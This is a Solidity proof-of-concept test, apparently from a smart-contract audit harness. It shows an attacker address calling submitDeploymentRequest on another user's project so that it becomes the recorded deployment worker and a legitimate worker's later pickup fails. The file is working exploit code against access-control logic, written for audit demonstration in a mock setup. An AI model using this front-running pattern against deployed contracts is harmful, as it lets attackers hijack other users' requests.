// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "./MockERC721.sol";

contract Exploit_509_L05_r1 is ExhibitHarness {
    MockERC721 nft;
    address userA = address(0xA1);
    address userB = address(0xB2);
    address attacker = address(0xBAD);
    address worker2 = address(0x2222);
    address worker3 = address(0x3333);
    bytes32 projectId1 = keccak256("project1");
    bytes32 projectId2 = keccak256("project2");
    bytes32 request1;
    bytes32 request2;
    string base64Proposal = "proposal";
    string serverURL = "https://example.com";

    function _setup() private {
        _impact("token_decimals", 18);
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(userA, 1);
        nft.mint(userB, 2);
        blueprint.addWhitelistAddress(userA);
        blueprint.addWhitelistAddress(userB);

        vm.prank(userA);
        request1 = blueprint.createAgentWithWhitelistUsers(projectId1, base64Proposal, dummyAddress, serverURL, 1);

        vm.prank(userB);
        request2 = blueprint.createAgentWithWhitelistUsers(projectId2, base64Proposal, dummyAddress, serverURL, 2);

        _attacker(attacker);
    }

    function exploit() internal override {
        _setup();

        vm.prank(worker2);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSelector(BlueprintCore.submitDeploymentRequest.selector, projectId1, request1)
        );
        assertTrue(okBefore, "before probe failed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectId2, request2);

        vm.prank(worker3);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSelector(BlueprintCore.submitDeploymentRequest.selector, projectId2, request2)
        );
        assertFalse(okAfter, "after probe succeeded");

        (, address deployWorker) = blueprint.requestDeploymentStatus(request2);
        assertEq(deployWorker, attacker, "deployWorker not attacker");
    }
}
